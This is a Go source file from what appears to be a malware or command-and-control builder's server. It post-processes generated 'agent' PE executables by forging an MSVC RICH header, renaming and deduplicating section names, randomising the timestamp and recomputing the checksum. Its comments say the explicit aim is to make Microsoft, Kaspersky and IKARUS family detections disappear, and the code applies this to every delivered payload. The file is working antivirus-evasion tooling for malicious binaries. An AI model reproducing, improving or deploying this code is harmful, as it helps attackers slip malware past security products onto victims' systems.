package main

// ============================================================================
// penorm.go —— 生成后的 agent PE 归一化（服务端内置，等价于 tools/pe_normalize.py）
//
// 为什么必须在服务端内做：沙盒对照显示，同一份 clang 产物
//   · 归一化过（RICH + 段名 + 随机时间戳 + 校验和） -> MSE/卡巴/IKARUS 家族检出消失
//   · 没归一化（clang 直出，无 RICH header）        -> 三家全部回来
// 之前这步只在本地用 python 脚本做过，服务端生成的 agent 是"裸"的，所以你在沙盒里看到的
// 家族名回来了。现在把它编进 BuildPayload，每个交付的 PE 都会自动归一化。
//
// 只改 PE 头与段名，不动任何代码/数据。
// ============================================================================

import (
	"encoding/binary"
	"math/rand"
	"time"
)

// 真实 MSVC 产物里常见的 Rich 条目（comp.id = productId<<16 | build）
var richEntries = [][2]uint32{
	{0x000018EB, 1},
	{0x000018EA, 5},
	{0x000018E9, 2},
	{0x000018E8, 1},
}

// mingw / GCC 特有段名 -> MSVC 习惯段名（MSVC 产物里不会出现 .rodata / .CRT / .idata）
var sectionRename = map[string]string{
	".idata":  ".rdata", // 导入表在 MSVC 里并入 .rdata
	".xdata":  ".pdata", // x64 异常表在 MSVC 里通常只有 .pdata
	".bss":    ".data",  // 未初始化数据并入 .data
	".rodata": ".rdata", // GCC 的只读数据段，MSVC 也叫 .rdata
	".CRT":    ".rdata", // mingw 的 C++ 初始化表，MSVC 放在 .rdata 的 .CRT$XCU 里
}

// 保留不动的段名（改名可能影响工具链/系统识别）
var sectionKeep = map[string]bool{
	".text": true, ".rsrc": true, ".reloc": true, ".tls": true,
}

func peU16(d []byte, o int) uint16 { return binary.LittleEndian.Uint16(d[o:]) }
func peU32(d []byte, o int) uint32 { return binary.LittleEndian.Uint32(d[o:]) }

func pePutU32(d []byte, o int, v uint32) { binary.LittleEndian.PutUint32(d[o:], v) }

// peChecksum 标准 PE 校验和（按 WORD 累加，含 carry；校验和字段本身按 0 计）
func peChecksum(d []byte, off int) uint32 {
	n := len(d)
	var saved [4]byte
	copy(saved[:], d[off:off+4])
	pePutU32(d, off, 0)

	var total uint64
	i := 0
	for ; i+1 < n; i += 2 {
		total += uint64(peU16(d, i))
		total = (total & 0xFFFF) + (total >> 16)
	}
	if i < n {
		total += uint64(d[i])
		total = (total & 0xFFFF) + (total >> 16)
	}
	copy(d[off:off+4], saved[:])
	total = (total & 0xFFFF) + (total >> 16)
	return uint32(total+uint64(n)) & 0xFFFFFFFF
}

// injectRich 在 DOS stub 尾部、PE 头之前写入 RICH header；返回写入字节数（0 = 空间不够）
func injectRich(d []byte, peOff int, rnd *rand.Rand) int {
	bodyLen := 4 + 8*len(richEntries) // DanS + pairs
	totalLen := bodyLen + 4 + 4       // + "Rich" + key
	start := peOff - totalLen
	if start < 0x40 {
		return 0
	}

	key := rnd.Uint32()
	off := start
	vals := make([]uint32, 0, 1+2*len(richEntries))
	vals = append(vals, 0x536E6144) // "DanS"（小端存储即 DanS）
	for _, p := range richEntries {
		vals = append(vals, p[0], p[1])
	}
	for _, v := range vals {
		pePutU32(d, off, v^key)
		off += 4
	}
	copy(d[off:off+4], []byte("Rich"))
	off += 4
	pePutU32(d, off, key)
	return totalLen
}

// peNormalize 返回归一化后的 PE 副本；非 PE 或结构异常时原样返回。
func peNormalize(data []byte, seed int64) []byte {
	if len(data) < 0x100 || data[0] != 'M' || data[1] != 'Z' {
		return data
	}
	peOff := int(peU32(data, 0x3C))
	if peOff <= 0 || peOff+24 > len(data) {
		return data
	}
	if data[peOff] != 'P' || data[peOff+1] != 'E' || data[peOff+2] != 0 || data[peOff+3] != 0 {
		return data
	}

	nsec := int(peU16(data, peOff+6))
	optSize := int(peU16(data, peOff+20))
	opt := peOff + 24
	if opt+2 > len(data) {
		return data
	}
	magic := peU16(data, opt)
	if magic != 0x20B && magic != 0x10B { // PE32+ / PE32
		return data
	}
	checksumOff := opt + 64
	if checksumOff+4 > len(data) {
		return data
	}

	out := make([]byte, len(data))
	copy(out, data)

	rnd := rand.New(rand.NewSource(seed))

	// 1) RICH header
	injectRich(out, peOff, rnd)

	// 2) 段名归一化 + 去重（mingw 会产出两个 .pdata / 两个 .data，MSVC 不会）
	secOff := opt + optSize
	seen := map[string]bool{}
	for i := 0; i < nsec; i++ {
		no := secOff + i*40
		if no+40 > len(out) {
			break
		}
		name := make([]byte, 0, 8)
		for j := 0; j < 8 && out[no+j] != 0; j++ {
			name = append(name, out[no+j])
		}
		cur := string(name)
		if mapped, ok := sectionRename[cur]; ok {
			cur = mapped
		}
		/* 重名处理：只对非保留段生效。重复段名本身就是 mingw 特征，
		   这里按 MSVC 产物里真实出现过的段名依次兜底
		   （可写：.data/.bss/.00cfg/.CRT；只读：.rdata/.didat/.gfids/.edata）。 */
		if !sectionKeep[cur] && seen[cur] {
			writable := peU32(out, no+36)&0x80000000 != 0 // IMAGE_SCN_MEM_WRITE
			var alts []string
			if writable {
				alts = []string{".data", ".bss", ".00cfg", ".CRT"}
			} else {
				alts = []string{".rdata", ".didat", ".gfids", ".edata"}
			}
			for _, a := range alts {
				if !seen[a] {
					cur = a
					break
				}
			}
		}
		if !sectionKeep[cur] {
			seen[cur] = true
		}
		if cur != string(name) {
			for j := 0; j < 8; j++ {
				if j < len(cur) {
					out[no+j] = cur[j]
				} else {
					out[no+j] = 0
				}
			}
		}
	}

	// 3) TimeDateStamp 随机到最近 3 年的合理窗口（不要每次都一样，也不要未来时间）
	span := int64(3 * 365 * 24 * 3600)
	ts := time.Now().Unix() - rnd.Int63n(span)
	pePutU32(out, peOff+8, uint32(ts))

	// 4) 重算校验和
	pePutU32(out, checksumOff, peChecksum(out, checksumOff))

	return out
}

// peSectionCount 返回 PE 的段数量（非 PE 返回 0）。
// 用途：build log 里带一个"指纹"，一眼区分 clang 版（5-6 段）与 gcc 版（10+ 段）。
func peSectionCount(data []byte) int {
	if len(data) < 0x40 || data[0] != 'M' || data[1] != 'Z' {
		return 0
	}
	peOff := int(peU32(data, 0x3C))
	if peOff <= 0 || peOff+8 > len(data) {
		return 0
	}
	if data[peOff] != 'P' || data[peOff+1] != 'E' {
		return 0
	}
	return int(peU16(data, peOff+6))
}
